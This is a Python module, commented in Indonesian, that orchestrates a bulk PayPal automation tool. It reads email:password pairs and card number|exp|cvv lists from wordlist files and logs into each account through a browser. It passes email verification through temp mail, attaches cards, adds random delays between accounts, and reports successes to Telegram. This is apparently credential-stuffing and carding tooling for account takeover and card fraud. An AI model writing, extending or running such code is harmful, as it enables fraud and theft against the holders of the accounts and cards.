"""Orkestrasi run: validasi input, mode manual & wordlist, resume, klasifikasi."""

from __future__ import annotations

import json
import random
import re
import time
from dataclasses import dataclass
from datetime import date
from pathlib import Path
from typing import Any

from config import INPUTS_DIR, LOGS_DIR, Settings
from core import browser, telegram
from core.logger import log, mask_card, new_run_id
from core.retry import StepFailed, retry
from flows import card, login, verify
from flows.common import shot

PROGRESS = LOGS_DIR / "progress.json"
EMAIL_RE = re.compile(r"^[^@\s]+@[^@\s]+\.[A-Za-z]{2,}$")


@dataclass
class Account:
    email: str
    password: str


@dataclass
class Card:
    number: str
    exp: str
    cvv: str
    holder: str = ""


# ------------------------------------------------------------------ validasi


def luhn_ok(number: str) -> bool:
    digits = [int(c) for c in number if c.isdigit()]
    if not 13 <= len(digits) <= 19:
        return False
    total = 0
    for i, d in enumerate(reversed(digits)):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def normalize_exp(raw: str) -> str:
    text = (raw or "").strip()
    m = re.match(r"^(\d{1,2})\s*[/\-. ]\s*(\d{2}|\d{4})$", text)
    if m:
        mm_s, yy_s = m.group(1), m.group(2)
    else:
        digits = re.sub(r"\D", "", text)
        if len(digits) not in (4, 6):
            raise ValueError("format kedaluwarsa harus MM/YY")
        if len(digits) == 4:
            mm_s, yy_s = digits[:2], digits[2:]
        else:
            mm_s, yy_s = digits[:2], digits[4:]
    mm = int(mm_s)
    yy = yy_s[-2:]
    if not 1 <= mm <= 12:
        raise ValueError("bulan kedaluwarsa tidak valid")
    year = 2000 + int(yy)
    today = date.today()
    if (year, mm) < (today.year, today.month):
        raise ValueError("kartu sudah kedaluwarsa")
    return f"{mm:02d}/{yy}"


def validate_account(email: str, password: str) -> Account:
    email = (email or "").strip()
    if not EMAIL_RE.match(email):
        raise ValueError(f"email tidak valid: {email!r}")
    if len(password or "") < 6:
        raise ValueError("password minimal 6 karakter")
    return Account(email, password)


def validate_card(number: str, exp: str, cvv: str, holder: str = "") -> Card:
    digits = re.sub(r"\D", "", number or "")
    if not luhn_ok(digits):
        raise ValueError("nomor kartu gagal Luhn/panjang")
    cvv_digits = re.sub(r"\D", "", cvv or "")
    if not 3 <= len(cvv_digits) <= 4:
        raise ValueError("CVV harus 3-4 digit")
    return Card(digits, normalize_exp(exp), cvv_digits, holder.strip())


# ------------------------------------------------------------------ wordlist


def read_lines(path: Path) -> list[str]:
    if not path.exists():
        raise FileNotFoundError(f"file tidak ada: {path}")
    out = []
    for raw in path.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = raw.strip()
        if line and not line.startswith("#"):
            out.append(line)
    return out


def load_accounts(path: Path) -> list[Account]:
    accounts = []
    for i, line in enumerate(read_lines(path), 1):
        if ":" not in line:
            log("wordlist", f"baris {i} tanpa ':' dilewati", status="warn")
            continue
        email, password = line.split(":", 1)
        try:
            accounts.append(validate_account(email, password))
        except ValueError as exc:
            log("wordlist", f"baris {i}: {exc}", status="warn")
    return accounts


def load_cards(path: Path) -> list[Card]:
    cards = []
    for i, line in enumerate(read_lines(path), 1):
        parts = [p.strip() for p in line.split("|")]
        if len(parts) < 3:
            log("wordlist", f"baris {i} format salah dilewati", status="warn")
            continue
        holder = parts[3] if len(parts) > 3 else ""
        try:
            cards.append(validate_card(parts[0], parts[1], parts[2], holder))
        except ValueError as exc:
            log("wordlist", f"baris {i}: {exc}", status="warn")
    return cards


# ------------------------------------------------------------------ resume


def save_progress(run_id: str, index: int, total: int) -> None:
    PROGRESS.write_text(
        json.dumps({"run_id": run_id, "index": index, "total": total, "ts": time.time()}),
        encoding="utf-8",
    )


def read_progress() -> int:
    try:
        return int(json.loads(PROGRESS.read_text(encoding="utf-8"))["index"])
    except Exception:  # noqa: BLE001
        return 0


# ------------------------------------------------------------------ satu akun


def run_single(
    browser_obj: Any,
    account: Account,
    card_data: Card,
    settings: Settings,
    run_id: str,
) -> dict:
    result = {
        "email": account.email,
        "card_last4": card_data.number[-4:],
        "status": "FAILED",
        "step": "start",
        "reason": "",
        "screenshot": "",
    }
    session = browser.new_session(browser_obj)
    try:
        retry(
            login.run,
            session.paypal,
            account.email,
            account.password,
            run_id,
            step="login",
            attempts=settings.max_attempts,
            backoff=settings.retry_backoff,
            page=session.paypal,
            shot_dir=Path("screenshots") / run_id,
        )
        result["step"] = "verify"
        verify.run(
            session.paypal,
            session.tempmail,
            account.email,
            settings,
            run_id,
        )
        result["step"] = "card"
        status, reason = card.run(
            session.paypal,
            {"number": card_data.number, "exp": card_data.exp, "cvv": card_data.cvv, "holder": card_data.holder},
            run_id,
        )
        result["status"], result["reason"] = status, reason
        result["screenshot"] = shot(session.paypal, run_id, f"final_{status.lower()}")
    except verify.VerifyBlocked as exc:
        result["status"], result["reason"] = "VERIFY_BLOCKED", str(exc)
        result["screenshot"] = shot(session.paypal, run_id, "blocked")
    except (StepFailed, Exception) as exc:  # noqa: BLE001
        result["status"] = "FAILED"
        result["reason"] = str(exc)[:160]
        result["screenshot"] = shot(session.paypal, run_id, "failed")
    finally:
        session.close()
    log(
        "result",
        f"{account.email} ****{result['card_last4']} -> {result['status']} ({result['reason']})",
        status=result["status"].lower(),
    )
    return result


# ------------------------------------------------------------------ mode


def run_manual(settings: Settings) -> int:
    run_id = new_run_id()
    print("\n── Data akun ──")
    email = input("Email PayPal: ").strip()
    import getpass

    password = getpass.getpass("Password PayPal: ")
    temp_address = input("Email temp mail: ").strip()
    if not EMAIL_RE.match(temp_address):
        print("Email temp mail tidak valid.")
        return 2

    print("\n── Data kartu ──")
    number = input("Nomor kartu: ").strip()
    exp = input("Kedaluwarsa (MM/YY): ").strip()
    cvv = getpass.getpass("CVV: ")
    holder = input("Nama di kartu (opsional): ").strip()

    try:
        account = validate_account(email, password)
        card_data = validate_card(number, exp, cvv, holder)
    except ValueError as exc:
        print(f"Input tidak valid: {exc}")
        return 2

    print("\n── Ringkasan ──")
    print(f"Email    : {account.email}")
    print(f"Temp mail: {temp_address}")
    print(f"Kartu    : {mask_card(card_data.number)}  exp {card_data.exp}")
    if input("Lanjut? (y/n): ").strip().lower() not in ("y", "ya", "yes"):
        print("Dibatalkan.")
        return 0

    pw, browser_obj = browser.launch(settings.headless)
    try:
        result = run_single(browser_obj, account, card_data, settings, run_id)
    finally:
        browser_obj.close()
        pw.stop()

    telegram.report(settings, [result], run_id)
    print(f"\nHasil: {result['status']} — {result['reason']}")
    return 0 if result["status"] == "SUCCESS" else 1


def run_wordlist(settings: Settings, resume: bool = False) -> int:
    run_id = new_run_id()
    accounts = load_accounts(INPUTS_DIR / "accounts.txt")
    cards = load_cards(INPUTS_DIR / "cards.txt")
    if not accounts or not cards:
        print("Wordlist kosong atau tidak valid.")
        return 2

    start = read_progress() if resume else 0
    print(f"Akun: {len(accounts)} | Kartu: {len(cards)} | mulai dari index {start}")
    if input("Lanjut? (y/n): ").strip().lower() not in ("y", "ya", "yes"):
        print("Dibatalkan.")
        return 0

    results: list[dict] = []
    pw, browser_obj = browser.launch(settings.headless)
    try:
        for index in range(start, len(accounts)):
            account = accounts[index]
            card_data = cards[index % len(cards)]
            log("batch", f"[{index + 1}/{len(accounts)}] {account.email}")
            results.append(run_single(browser_obj, account, card_data, settings, run_id))
            save_progress(run_id, index + 1, len(accounts))
            if index + 1 < len(accounts):
                time.sleep(random.uniform(settings.account_delay_min, settings.account_delay_max))
    except KeyboardInterrupt:
        log("batch", "dihentikan pengguna, kirim status parsial", status="warn")
    finally:
        browser_obj.close()
        pw.stop()

    telegram.report(settings, results, run_id)
    ok = sum(1 for r in results if r["status"] == "SUCCESS")
    print(f"\nSelesai: {len(results)} diproses, {ok} berhasil")
    return 0
